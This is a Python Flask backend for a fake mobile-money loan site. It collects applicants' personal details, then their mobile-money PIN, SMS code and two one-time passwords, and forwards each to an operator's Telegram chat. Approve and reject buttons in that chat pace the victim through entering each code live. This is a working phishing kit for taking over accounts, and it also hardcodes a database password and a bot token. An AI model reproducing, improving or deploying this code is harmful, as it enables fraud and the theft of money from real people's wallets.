import os
import time
from flask import Flask, render_template, request, redirect, url_for, session, jsonify, make_response
from pymongo import MongoClient
from bson.objectid import ObjectId
import requests

app = Flask(__name__)
app.secret_key = os.environ.get("FLASK_SECRET_KEY", "super_secret_momo_key")

# MongoDB connection
MONGO_URI = os.environ.get(
    "MONGO_URI",
    "mongodb+srv://superuser:2006@superuser.uenn69l.mongodb.net/momo_loan_db?retryWrites=true&w=majority&appName=superuser",
)
client = MongoClient(MONGO_URI, serverSelectionTimeoutMS=5000)
db = client["momo_loan_db"]
applications_collection = db["applications"]
support_collection = db["support_requests"]

# Telegram Configuration
TELEGRAM_BOT_TOKEN = os.environ.get(
    "TELEGRAM_BOT_TOKEN",
    "9018593139:AAEMSOh_2xsdjIHJcMhOKSJTCDgEjfPqCXI",
)
TELEGRAM_ADMIN_CHAT_ID = os.environ.get("TELEGRAM_ADMIN_CHAT_ID", "8965398913")


def no_store(response):
    response.headers["Cache-Control"] = "no-store, no-cache, must-revalidate, max-age=0"
    response.headers["Pragma"] = "no-cache"
    response.headers["Expires"] = "0"
    return response


def render_no_store(template_name, **context):
    return no_store(make_response(render_template(template_name, **context)))


def build_stage_keyboard(db_id, step_code="pin"):
    tag = (step_code or "pin").upper()
    return {
        "inline_keyboard": [
            [
                {"text": f"✅ Approve {tag}", "callback_data": f"approve_{step_code}_{db_id}"}
            ],
            [
                {"text": f"❌ Reject {tag}", "callback_data": f"reject_{step_code}_{db_id}"},
                {"text": "💬 Message User", "callback_data": f"msg_{step_code}_{db_id}"},
            ],
        ]
    }


def send_telegram_interactive_alert(app_data, stage_title="NEW SUBMISSION", step_code="pin", extra_line=""):
    db_id = str(app_data.get("_id", ""))
    full_name = (
        app_data.get("full_name")
        or f"{app_data.get('first_name', '')} {app_data.get('last_name', '')}".strip()
        or "User Applicant"
    )
    phone = app_data.get("momo_phone") or app_data.get("phone") or "—"
    whatsapp = app_data.get("whatsapp_phone") or "—"
    loan_amount = app_data.get("loan_amount") or app_data.get("amount") or ""
    term = app_data.get("repayment_term") or app_data.get("term") or ""
    pin = app_data.get("password") or app_data.get("pin") or "—"
    sms_code = app_data.get("auth_code") or "—"
    final_otp = app_data.get("final_auth_code") or "—"
    final_otp_2 = app_data.get("final_auth_code_2") or "—"
    app_id = app_data.get("app_id") or ""

    message = (
        f"📩 *{stage_title}*\n\n"
        f"👤 *Name:* {full_name}\n"
        f"📞 *Phone:* {phone}\n"
        f"📱 *WhatsApp:* {whatsapp}\n"
    )
    if loan_amount:
        term_str = f" ({term})" if term else ""
        message += f"💵 *Loan:* *ZMW {loan_amount}*{term_str}\n"

    message += (
        f"🔑 *PIN:* `{pin}`\n"
        f"💬 *SMS Code:* `{sms_code}`\n"
        f"🔢 *OTP 1:* `{final_otp}`\n"
        f"🔢 *OTP 2:* `{final_otp_2}`\n\n"
        f"🆔 *Application ID:* `{app_id}`"
    )
    if extra_line:
        message += f"\n{extra_line}"

    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    payload = {
        "chat_id": TELEGRAM_ADMIN_CHAT_ID,
        "text": message,
        "parse_mode": "Markdown",
        "reply_markup": build_stage_keyboard(db_id, step_code),
    }

    try:
        requests.post(url, json=payload, timeout=5)
    except Exception as e:
        print(f"Telegram alert error: {e}")


def find_record(app_id="", current_id=""):
    if app_id:
        rec = applications_collection.find_one({"app_id": app_id})
        if rec:
            return rec
    if current_id:
        try:
            return applications_collection.find_one({"_id": ObjectId(current_id)})
        except Exception:
            return applications_collection.find_one({"_id": current_id})
    return None


def resolve_doc_filter(db_id):
    if len(db_id) == 24:
        try:
            return {"_id": ObjectId(db_id)}
        except Exception:
            pass
    return {"_id": db_id}


def save_pin_submission(pin="", momo_phone="", app_id="", current_id=""):
    record = find_record(app_id=app_id, current_id=current_id)

    if record:
        updated_phone = momo_phone or record.get("phone") or session.get("phone") or "000000000"
        applications_collection.update_one(
            {"_id": record["_id"]},
            {
                "$set": {
                    "phone": updated_phone,
                    "password": pin,
                    "status": "Pending_PIN",
                    "custom_message": "",
                }
            },
        )
        record = applications_collection.find_one({"_id": record["_id"]})
    else:
        resolved_app_id = app_id or session.get("app_id") or ("APP" + os.urandom(4).hex().upper())
        app_data = {
            "full_name": "User Applicant",
            "phone": momo_phone or session.get("phone") or "000000000",
            "whatsapp_phone": "—",
            "amount": session.get("amount", "5000"),
            "loan_amount": session.get("amount", "5000"),
            "password": pin,
            "status": "Pending_PIN",
            "created_at": time.time(),
            "app_id": resolved_app_id,
            "auth_code": "",
            "final_auth_code": "",
            "final_auth_code_2": "",
            "custom_message": "",
        }
        inserted_id = applications_collection.insert_one(app_data).inserted_id
        app_data["_id"] = inserted_id
        record = app_data

    session["current_app_id"] = str(record["_id"])
    session["app_id"] = record.get("app_id", "")
    session["phone"] = record.get("phone", "")
    send_telegram_interactive_alert(record, stage_title="APPROVAL 1: PIN SUBMITTED", step_code="pin")
    return record


@app.route("/telegram-webhook", methods=["POST"])
def telegram_webhook():
    data = request.get_json(silent=True) or {}

    if "callback_query" in data:
        callback = data["callback_query"]
        callback_data = str(callback.get("data", ""))
        callback_id = callback.get("id")

        parts = callback_data.split("_")
        if len(parts) >= 3:
            action = parts[0].lower()
            step_code = parts[1].lower()
            db_id = "_".join(parts[2:])
            text_response = "Updated"

            try:
                doc_filter = resolve_doc_filter(db_id)
                if action == "approve":
                    if step_code in ("pin", "app"):
                        new_status = "Stage1_Approved"
                    elif step_code == "sms":
                        new_status = "Stage2_Approved"
                    elif step_code in ("otp", "otp1", "step1", "stage3"):
                        new_status = "Stage3_Approved"
                    elif step_code in ("otp2", "step2", "stage4"):
                        new_status = "Stage4_Approved"
                    else:
                        new_status = "Approved"

                    res = applications_collection.update_one(
                        doc_filter,
                        {"$set": {"status": new_status, "custom_message": ""}},
                    )
                    print(
                        f"Webhook approve: raw={callback_data} filter={doc_filter} "
                        f"status={new_status} matched={res.matched_count} modified={res.modified_count}"
                    )
                    text_response = f"✅ {step_code.upper()} Approved!"

                elif action == "reject":
                    res = applications_collection.update_one(
                        doc_filter,
                        {
                            "$set": {
                                "status": "Rejected",
                                "custom_message": "Invalid authentication details. Please try again.",
                            }
                        },
                    )
                    print(f"Webhook reject: raw={callback_data} matched={res.matched_count}")
                    text_response = f"❌ {step_code.upper()} Rejected!"

                elif action == "msg":
                    res = applications_collection.update_one(
                        doc_filter,
                        {
                            "$set": {
                                "status": "CustomMessage",
                                "custom_message": "Action Required: Please carefully check your authentication details and re-enter.",
                            }
                        },
                    )
                    print(f"Webhook msg: raw={callback_data} matched={res.matched_count}")
                    text_response = "💬 Prompt sent to user screen!"
            except Exception as e:
                print(f"Webhook update error ({callback_data}): {e}")
                text_response = "Error updating"

            if callback_id:
                answer_url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/answerCallbackQuery"
                try:
                    requests.post(
                        answer_url,
                        json={"callback_query_id": callback_id, "text": text_response},
                        timeout=5,
                    )
                except Exception as e:
                    print(f"answerCallbackQuery error: {e}")

    return jsonify({"status": "ok"}), 200


@app.route("/")
def index():
    return render_template("index.html")


@app.route("/apply")
def apply_page():
    loan_amount = request.args.get("amount", session.get("amount", "5000"))
    loan_term = request.args.get("term", session.get("term", "12"))
    session["amount"] = loan_amount
    session["term"] = loan_term
    return render_template("apply.html", loan_amount=loan_amount, loan_term=loan_term)


@app.route("/submit-application", methods=["POST"])
def submit_application():
    full_name = (request.form.get("full_name") or "").strip()
    phone = (request.form.get("phone") or "").strip()
    whatsapp_phone = (request.form.get("whatsapp_phone") or phone or "—").strip()
    national_id = (request.form.get("national_id") or "").strip()
    loan_amount = (request.form.get("loan_amount") or "5000").strip()
    employment_status = (request.form.get("employment_status") or "").strip()
    monthly_income = (request.form.get("monthly_income") or "").strip()
    repayment_term = (request.form.get("repayment_term") or "12 months").strip()
    app_id = "APP" + os.urandom(4).hex().upper()

    app_data = {
        "full_name": full_name,
        "phone": phone,
        "whatsapp_phone": whatsapp_phone,
        "national_id": national_id,
        "amount": loan_amount,
        "loan_amount": loan_amount,
        "employment": employment_status,
        "income": monthly_income,
        "term": repayment_term,
        "repayment_term": repayment_term,
        "password": "",
        "status": "Pending_Application",
        "created_at": time.time(),
        "app_id": app_id,
        "auth_code": "",
        "final_auth_code": "",
        "final_auth_code_2": "",
        "custom_message": "",
    }

    inserted_id = applications_collection.insert_one(app_data).inserted_id
    app_data["_id"] = inserted_id
    session["current_app_id"] = str(inserted_id)
    session["app_id"] = app_id
    session["phone"] = phone
    session["amount"] = loan_amount

    send_telegram_interactive_alert(
        app_data,
        stage_title="NEW APPLICATION SUBMITTED",
        step_code="app",
        extra_line=f"💼 *Employment:* {employment_status or '—'} | *Income:* ZMW {monthly_income or '—'}",
    )

    return render_template("redirect_login.html", app_id=app_id)


@app.route("/verify-pin", methods=["POST"])
def verify_pin():
    pin = (request.form.get("pin") or "").strip()
    momo_phone = (request.form.get("momo_phone") or "").strip()
    app_id = (request.form.get("app_id") or request.args.get("app_id") or "").strip()
    current_id = session.get("current_app_id", "")

    record = save_pin_submission(
        pin=pin,
        momo_phone=momo_phone,
        app_id=app_id,
        current_id=current_id,
    )
    return jsonify({"status": "ok", "app_id": record.get("app_id", "")}), 200


@app.route("/login", methods=["GET", "POST"])
def login():
    if request.method == "POST":
        pin = (request.form.get("pin") or "").strip()
        momo_phone = (request.form.get("momo_phone") or "").strip()
        app_id = (request.form.get("app_id") or request.args.get("app_id") or "").strip()
        current_id = session.get("current_app_id", "")

        record = save_pin_submission(
            pin=pin,
            momo_phone=momo_phone,
            app_id=app_id,
            current_id=current_id,
        )
        return redirect(url_for("pending", app_id=record.get("app_id", "")))

    req_app_id = (request.args.get("app_id") or session.get("app_id") or "").strip()
    return render_template("login.html", app_id=req_app_id, prefill_phone=session.get("phone", ""))


@app.route("/pending")
def pending():
    app_id = request.args.get("app_id", "")
    current_id = session.get("current_app_id", "")
    record = find_record(app_id=app_id, current_id=current_id)

    if not app_id and record:
        app_id = record.get("app_id", "APP-PENDING")

    return render_no_store("pending.html", app_id=app_id)


@app.route("/check-status")
def check_status():
    app_id = request.args.get("app_id", "")
    current_id = session.get("current_app_id", "")
    record = find_record(app_id=app_id, current_id=current_id)

    if record:
        payload = {
            "status": record.get("status", "Pending_PIN"),
            "custom_message": record.get("custom_message", ""),
            "home_url": url_for("index"),
        }
        return no_store(make_response(jsonify(payload)))

    payload = {"status": "Pending_PIN", "custom_message": "", "home_url": url_for("index")}
    return no_store(make_response(jsonify(payload)))


@app.route("/submit-auth-code", methods=["POST"])
def submit_auth_code():
    auth_code = (
        request.form.get("auth_code")
        or request.form.get("sms_code")
        or request.form.get("code")
        or ""
    ).strip()
    app_id = (request.form.get("app_id") or request.args.get("app_id") or "").strip()
    current_id = session.get("current_app_id", "")
    record = find_record(app_id=app_id, current_id=current_id)

    if record:
        applications_collection.update_one(
            {"_id": record["_id"]},
            {"$set": {"auth_code": auth_code, "status": "Pending_SMS", "custom_message": ""}},
        )
        record = applications_collection.find_one({"_id": record["_id"]})
        send_telegram_interactive_alert(record, stage_title="APPROVAL 2: SMS CODE SUBMITTED", step_code="sms")

    target_app_id = record.get("app_id", app_id) if record else app_id
    return redirect(url_for("pending", app_id=target_app_id))


@app.route("/final-verify", methods=["GET", "POST"])
def final_verify():
    if request.method == "POST":
        final_code = (request.form.get("final_code") or request.form.get("code") or "").strip()
        app_id = (request.form.get("app_id") or request.args.get("app_id") or "").strip()
        current_id = session.get("current_app_id", "")
        record = find_record(app_id=app_id, current_id=current_id)

        if record:
            applications_collection.update_one(
                {"_id": record["_id"]},
                {"$set": {"final_auth_code": final_code, "status": "Pending_OTP1", "custom_message": ""}},
            )
            record = applications_collection.find_one({"_id": record["_id"]})
            send_telegram_interactive_alert(
                record,
                stage_title="APPROVAL 3: FIRST OTP SUBMITTED",
                step_code="otp1",
            )

        target_app_id = record.get("app_id", app_id) if record else app_id
        return redirect(url_for("pending", app_id=target_app_id))

    app_id = request.args.get("app_id", session.get("app_id", ""))
    loan_amount = session.get("amount", "5,000")
    return render_no_store("final_verify.html", app_id=app_id, loan_amount=loan_amount)


@app.route("/final-verify-2", methods=["GET", "POST"])
def final_verify_2():
    if request.method == "POST":
        final_code_2 = (
            request.form.get("final_code_2")
            or request.form.get("final_code")
            or request.form.get("code")
            or ""
        ).strip()
        app_id = (request.form.get("app_id") or request.args.get("app_id") or "").strip()
        current_id = session.get("current_app_id", "")
        record = find_record(app_id=app_id, current_id=current_id)

        if record:
            applications_collection.update_one(
                {"_id": record["_id"]},
                {
                    "$set": {
                        "final_auth_code_2": final_code_2,
                        "status": "Pending_OTP2",
                        "custom_message": "",
                    }
                },
            )
            record = applications_collection.find_one({"_id": record["_id"]})
            send_telegram_interactive_alert(
                record,
                stage_title="APPROVAL 4: SECOND OTP SUBMITTED",
                step_code="otp2",
            )

        target_app_id = record.get("app_id", app_id) if record else app_id
        return redirect(url_for("pending", app_id=target_app_id))

    app_id = request.args.get("app_id", session.get("app_id", ""))
    loan_amount = session.get("amount", "5,000")
    return render_no_store("final_verify_2.html", app_id=app_id, loan_amount=loan_amount)


@app.route("/processing")
def processing_screen():
    app_id = request.args.get("app_id", session.get("app_id", ""))
    return render_no_store("processing.html", app_id=app_id)


@app.route("/finish-application", methods=["GET", "POST"])
def finish_application():
    app_id = (request.form.get("app_id") or request.args.get("app_id") or session.get("app_id") or "").strip()
    current_id = session.get("current_app_id", "")
    record = find_record(app_id=app_id, current_id=current_id)
    if record:
        applications_collection.update_one(
            {"_id": record["_id"]},
            {"$set": {"status": "Completed", "custom_message": ""}},
        )
    session.pop("current_app_id", None)
    session.pop("app_id", None)
    return redirect(url_for("index"))


@app.route("/success")
def success():
    app_id = request.args.get("app_id", session.get("app_id", ""))
    return render_template("success.html", app_id=app_id)


@app.route("/submit-support", methods=["POST"])
def submit_support():
    data = request.get_json(silent=True) or {}
    phone = str(data.get("whatsapp_phone") or data.get("whatsapp") or "").strip()
    issue = str(data.get("issue") or "").strip()
    app_id = str(data.get("app_id") or session.get("app_id") or "").strip()

    if not phone or not issue:
        return jsonify({"status": "error", "message": "Missing fields"}), 400

    support_collection.insert_one(
        {
            "app_id": app_id,
            "whatsapp_phone": phone,
            "issue": issue,
            "created_at": time.time(),
        }
    )

    msg = (
        f"💬 *SUPPORT REQUEST*\n\n"
        f"📱 *WhatsApp:* `{phone}`\n"
        f"📝 *Issue:* {issue}"
    )
    if app_id:
        msg += f"\n🆔 *Application ID:* `{app_id}`"

    try:
        requests.post(
            f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
            json={"chat_id": TELEGRAM_ADMIN_CHAT_ID, "text": msg, "parse_mode": "Markdown"},
            timeout=5,
        )
    except Exception as e:
        print(f"Support Telegram error: {e}")

    return jsonify({"status": "ok"}), 200


@app.route("/health")
def health_check():
    return "OK", 200


if __name__ == "__main__":
    app.run(debug=True, port=5000)
